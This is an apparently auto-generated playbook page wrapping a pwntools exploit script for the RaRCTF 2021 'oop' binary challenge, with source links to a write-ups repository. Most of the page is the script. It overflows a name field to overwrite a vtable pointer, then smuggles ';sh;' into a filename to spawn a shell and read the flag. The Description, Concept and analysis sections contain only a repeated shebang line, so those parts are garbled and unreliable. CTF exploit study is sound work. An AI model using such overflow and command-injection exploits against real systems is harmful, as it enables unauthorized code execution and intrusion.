# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-84405E1D9FA9F11B`
> Repository: nobodyisnobody/write-ups
> Original path: RaRCTF.2021/pwn/oop/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RaRCTF.2021/pwn/oop/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** RaRCTF.2021
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.terminal = ['xfce4-terminal', '--title=GDB-Pwn', '--zoom=0', '--geometry=128x98+1100+0', '-e']
context.log_level = 'error'

exe = ELF('./oop.patched')

host, port = "{target_ip}", "62750"

def buy(name):
  p.sendlineafter('>','3')
  p.sendlineafter('>','1')
  p.sendlineafter('animal? ', name)

def sell(idx):
  p.sendlineafter('>','2')
  p.sendlineafter('animal? ', str(idx))
  p.sendlineafter('>','1')

def rename(idx, name):
  p.sendlineafter('>','2')
  p.sendlineafter("animal? ", str(idx))
  p.sendlineafter("> ", "3")
  p.sendlineafter("animal? ", name)

if args.REMOTE:
  p = remote(host,port)
else:
  if args.GDB:
    p = gdb.debug([exe.path], gdbscript = '''
    source ~/gdb.plugins/gef/gef.py
    b main
    c
     ''')
  else:
    p = process(exe.path)

buy('A')
buy('B')
rename(0, b'A'*36 + p64(0x405048))		# replace vtable , for changing sell() return value
sell(1)

# we buy a translator now that we are rich
p.sendlineafter('> ', '4')
# and two more animals
buy('C')
buy('D')
# overflow in char type[16],  for command injection
rename(1, b"A"*36 + p64(0x405048) + 'cow.txt e;sh;' )

# launch translate & our command injection
p.sendlineafter('> ', '2')
p.sendlineafter('animal? ', '2')
p.sendlineafter('> ', '4')

# now we got shell
p.sendline('id;cat flag*')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `RaRCTF.2021/pwn/oop/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RaRCTF.2021/pwn/oop/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
